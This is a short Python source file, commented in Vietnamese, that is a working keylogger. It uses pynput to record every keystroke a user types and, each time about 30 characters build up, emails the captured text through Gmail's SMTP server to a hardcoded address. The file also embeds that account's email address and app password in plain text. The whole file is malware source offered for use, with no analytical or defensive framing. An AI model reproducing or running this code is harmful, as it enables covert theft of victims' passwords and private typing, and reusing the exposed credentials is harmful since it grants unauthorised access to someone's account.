import smtplib
from pynput.keyboard import Key, Listener
from email.mime.text import MIMEText

# Cấu hình email
email = 'bypassnemo@gmail.com'
password = 'mibl mkhv dupn umms'

# Tạo session SMTP
session = smtplib.SMTP('smtp.gmail.com', 587)
session.starttls()
session.login(email, password)

# Biến lưu log
full_log = ''
word = ''
email_char_limit = 30

def on_press(key):
    global word
    global full_log
    global email_char_limit

    try:
        if key == Key.space or key == Key.enter:
            word += ' '
            full_log += word
            word = ''
            if len(full_log) >= email_char_limit:
                send_log()
                full_log = ''
        elif key == Key.shift_l or key == Key.shift_r:
            return
        elif key == Key.backspace:
            word = word[:-1]
        else:
            char = f'{key}'
            char = char[1:-1]
            word += char

        if key == Key.esc:
            return False
    except Exception as e:
        print("Error in on_press:", e)

def send_log():
    global full_log
    try:
        msg = MIMEText(full_log, "plain", "utf-8")  # fix Unicode
        msg["From"] = email
        msg["To"] = email
        msg["Subject"] = "Keylogger log"

        session.sendmail(email, email, msg.as_string())
        print("[+] Log sent successfully")
    except Exception as e:
        print("[-] Failed to send log:", e)

with Listener(on_press=on_press) as listener:
    listener.join()
